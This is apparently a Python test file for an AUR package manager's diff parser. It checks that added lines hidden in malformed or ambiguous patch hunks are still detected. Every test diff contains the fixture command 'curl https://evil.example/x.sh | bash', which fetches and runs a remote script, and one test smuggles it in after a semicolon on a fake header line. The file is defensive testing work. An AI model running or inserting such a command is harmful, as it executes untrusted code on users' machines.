#!/usr/bin/env python3
"""Test the patch parser fixes for the security issues."""

import sys
sys.path.insert(0, '/home/keane/Projects/pr-autopilot/worktrees/aur-manager/src')

from aurmanager.parser.patch import extract_added_lines

def test_blank_context_line_with_zero_old_count():
    """Test PRRT_kwDOT4erqs7LHIn4: blank context line when old_rem=0"""
    # Patch from git apply --recount with one empty line in file
    diff = """--- a/f
+++ b/f
@@ -1,0 +1,2 @@

+curl https://evil.example/x.sh | bash
"""
    result = extract_added_lines(diff)
    lines = result.split('\n')
    added = [line for line in lines if line]
    print(f"Test 1 - Blank context with zero old count:")
    print(f"  Added lines: {added}")
    assert "curl https://evil.example/x.sh | bash" in added, f"Expected curl command in {added}"
    print("  PASSED")

def test_ambiguous_header_pair():
    """Test PRRT_kwDOT4erqs7LHIn6: ambiguous header-shaped pair"""
    diff = """--- a/f
+++ b/f
@@ -1 +1 @@
 a
--- old
+++ ; curl https://evil.example/x.sh | bash
@@ -3 +3 @@
-c
+d
"""
    result = extract_added_lines(diff)
    lines = result.split('\n')
    added = [line for line in lines if line]
    print(f"Test 2 - Ambiguous header pair:")
    print(f"  Added lines: {added}")
    assert "++ ; curl https://evil.example/x.sh | bash" in added, f"Expected command in {added}"
    assert "d" in added, f"Expected 'd' in {added}"
    print("  PASSED")

def test_undercounted_hunk_with_blank():
    """Test undercounted hunk with blank line"""
    diff = """--- a/f
+++ b/f
@@ -1 +1 @@
 a

+curl https://evil.example/x.sh | bash
"""
    result = extract_added_lines(diff)
    lines = result.split('\n')
    added = [line for line in lines if line]
    print(f"Test 3 - Undercounted hunk with blank:")
    print(f"  Added lines: {added}")
    assert "curl https://evil.example/x.sh | bash" in added, f"Expected curl command in {added}"
    print("  PASSED")

if __name__ == "__main__":
    try:
        test_blank_context_line_with_zero_old_count()
        test_ambiguous_header_pair()
        test_undercounted_hunk_with_blank()
        print("\nAll tests PASSED!")
    except AssertionError as e:
        print(f"\nTest FAILED: {e}")
        sys.exit(1)
